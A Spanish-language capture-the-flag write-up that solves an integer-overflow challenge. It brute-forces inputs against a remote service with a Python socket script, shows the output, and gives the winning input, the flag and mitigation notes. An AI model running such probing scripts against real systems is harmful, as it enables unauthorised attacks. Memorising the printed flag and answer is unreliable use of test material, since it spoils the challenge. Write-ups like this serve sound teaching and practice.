# TH-003 — Integer Overflow (Technique 6)

## Estado
**Completado.** La bandera fue obtenida y confirmada en el servicio remoto.

## Datos del reto
- Plataforma: Tropical Hunters CTF
- Técnica: Integer Overflow
- Host: `chals.tropicalhunters.com`
- Puerto: `9007`
- Entrada permitida: entero entre `0` y `100`
- Binario: `challenge` (binario original conservado)

## Objetivo
Encontrar un pago válido que haga que la suma de la deuda y el pago produzca cero mediante desbordamiento de un entero sin signo de 32 bits.

## Fundamento técnico
Una suma unsigned de 32 bits opera módulo (2^{32}):

```text
resultado = (deuda + pago) mod 2^32
```

El pago que satisface la condición, confirmado por el servicio, es:

```text
pago = 16
```

Si la comprobación del servicio consiste en que la suma envuelta sea exactamente cero, el valor previo de la deuda que corresponde a ese pago es:

```text
2^32 - 16 = 4,294,967,280 = 0xFFFFFFF0
```

Este valor se deduce matemáticamente del pago ganador; la evidencia directa del reto es la respuesta satisfactoria del servidor al enviar `16`.

## Procedimiento de resolución
Se probaron valores en orden ascendente dentro del rango permitido, abriendo una conexión TCP independiente para cada pago. El proceso se detuvo al recibir la bandera en el pago 16.

Conexión manual:

```bash
nc chals.tropicalhunters.com 9007
```

Entrada ganadora:

```text
16
```

Prueba automatizada utilizada:

```python
import socket
import re

HOST = "chals.tropicalhunters.com"
PORT = 9007

for pago in range(101):
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        s.settimeout(2)
        s.recv(4096)
        s.sendall(f"{pago}\\n".encode())

        respuesta = b""
        while True:
            try:
                parte = s.recv(4096)
                if not parte:
                    break
                respuesta += parte
            except socket.timeout:
                break

    texto = respuesta.decode(errors="replace")
    bandera = re.search(r"TH\\{[^}]+\\}", texto)
    if bandera:
        print(f"Pago ganador: {pago}")
        print(bandera.group())
        break
```

## Evidencia
Salida observada en Termux:

```text
Pago 0: The debt remains outstanding.
Pago 1: The debt remains outstanding.
...
Pago 15: The debt remains outstanding.

¡BANDERA ENCONTRADA! Pago: 16
TH{4WlMGgczl5uyXw0HXje5IGQv}
```

## Resultado
- Pago válido confirmado: **16**
- Bandera: `TH{4WlMGgczl5uyXw0HXje5IGQv}`
- Estado: **Completado**

## Mitigación
- Validar los límites antes de realizar operaciones aritméticas.
- Detectar explícitamente el desbordamiento antes de sumar.
- Utilizar tipos y operaciones con comprobación de overflow cuando corresponda.
- No confiar en que una suma unsigned conserve el valor matemático esperado.

## Aprendizajes
El desbordamiento de un entero unsigned de 32 bits hace que la aritmética avance módulo (2^{32}). Un pago pequeño puede provocar que una deuda representada cerca del límite máximo vuelva a cero al sumar, si la lógica de validación no contempla el overflow.
